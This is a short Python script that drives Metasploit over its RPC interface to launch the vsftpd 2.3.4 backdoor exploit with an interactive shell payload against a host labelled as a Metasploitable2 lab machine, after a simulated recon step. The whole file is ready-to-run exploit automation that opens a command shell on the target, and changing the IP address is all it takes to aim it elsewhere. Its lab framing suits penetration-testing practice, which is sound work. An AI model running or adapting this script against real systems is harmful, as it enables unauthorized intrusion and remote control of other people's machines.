from pymetasploit3.msfrpc import MsfRpcClient

def connect_msf():
    print("[*] Connecting to Metasploit RPC...")
    client = MsfRpcClient(
        password='msf',
        server='127.0.0.1',
        port=55553
    )
    print("[+] Connected to Metasploit")
    return client

def reconnaissance(target):
    print(f"[+] Performing recon on {target}")
    # Example recon result (simulated)
    return {
        "ip": target,
        "service": "ftp",
        "port": 21
    }

def exploit(client, recon_data):
    if recon_data["service"] == "ftp":
        print("[+] FTP service detected, selecting exploit")
        exploit = client.modules.use(
            'exploit', 'unix/ftp/vsftpd_234_backdoor'
        )
        exploit['RHOSTS'] = recon_data["ip"]

        payload = client.modules.use(
            'payload', 'cmd/unix/interact'
        )

        print("[+] Executing exploit...")
        exploit.execute(payload=payload)

if __name__ == "__main__":
    target_ip = "192.168.56.101"  # Metasploitable2
    msf = connect_msf()
    recon_data = reconnaissance(target_ip)
    exploit(msf, recon_data)




